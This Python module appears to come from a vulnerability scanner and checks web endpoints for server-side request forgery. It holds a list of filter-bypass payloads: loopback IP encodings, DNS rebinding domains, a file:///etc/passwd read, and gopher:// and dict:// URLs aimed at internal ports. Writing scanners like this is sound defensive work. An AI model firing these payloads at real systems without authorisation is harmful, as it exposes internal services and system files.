"""
SSRF 高级绕过检测 POC
检测SSRF防御绕过（127.0.0.1变体、URL解析差异、协议绕过等）
"""
from modules.poc.base import BasePOC
from modules.poc.base import ScanResult
from core.config import SEVERITY_HIGH
import re


class SSRFAdvancedPOC(BasePOC):
    tags = ["ssrf"]
    name = "SSRF高级绕过检测"
    severity = SEVERITY_HIGH
    category = "SSRF"

    async def check(self):
        ssrf_params = [
            "url", "uri", "path", "resource", "redirect", "file",
            "page", "doc", "document", "folder", "root", "src", "source",
            "link", "host", "port", "to", "out", "data", "reference",
        ]

        # 127.0.0.1 绕过变体
        bypass_payloads = [
            "http://127.0.0.1",
            "http://0.0.0.0",
            "http://localhost",
            "http://[::1]",
            "http://127.0.0.1:25",
            "http://0x7f000001",          # 十六进制
            "http://2130706433",           # 十进制
            "http://127.1",                # 省略格式
            "http://127.0.0.1.nip.io",   # DNS解析绕过
            "http://localtest.me",         # 指向127.0.0.1的域名
            "http://url===http://127.0.0.1",  # URL混淆
            "file:///etc/passwd",         # 协议绕过
            "dict://127.0.0.1:11211/",  # 其他协议
            "gopher://127.0.0.1:25/_",  # gopher协议
        ]

        # 常见易受SSRF攻击的端点
        ssrf_endpoints = [
            "/fetch", "/api/fetch", "/proxy", "/api/proxy",
            "/preview", "/api/preview", "/read", "/api/read",
            "/import", "/api/import", "/export", "/api/export",
            "/webhook", "/api/webhook", "/callback", "/api/callback",
        ]

        for endpoint in ssrf_endpoints:
            url = self._build_url(endpoint)
            try:
                resp = await self.http.get(url)
                if not resp or resp.get("status", 0) == 404:
                    continue

                # 测试SSRF绕过payload
                for param in ssrf_params[:5]:
                    for payload in bypass_payloads[:5]:  # 限制数量
                        test_url = f"{url}?{param}={payload}"
                        try:
                            resp = await self.http.get(test_url, timeout=5)
                            if not resp:
                                continue

                            body = resp.get("text", "")
                            # 检测内网服务特征
                            internal_indicators = [
                                "root:", "daemon:", "bin:",        # /etc/passwd
                                "localhost", "127.0.0.1",        # 本地回环
                                "Apache", "nginx", "IIS",         # Web服务
                                "MySQL", "Redis", "Memcached",    # 数据库/缓存
                                "220 ", "221 ", "230 ", "331 ",   # FTP/SMTP/MySQL/PostgreSQL banner
                                "SSH-",                          # SSH banner
                            ]
                            for indicator in internal_indicators:
                                if indicator in body:
                                    self.logger.add_result(ScanResult(
                                        module="漏洞扫描",
                                        name=self.name,
                                        severity=self.severity,
                                        target=test_url,
                                        detail=f"SSRF绕过：参数 {param} 未有效过滤内网访问",
                                        evidence=f"Payload: {payload[:50]}, 响应包含内网特征: {indicator}",
                                        solution="使用白名单验证URL，禁止访问内网地址，部署SSRF防护网关"
                                    ))
                                    return True
                        except Exception:
                            continue

            except Exception:
                continue

        return None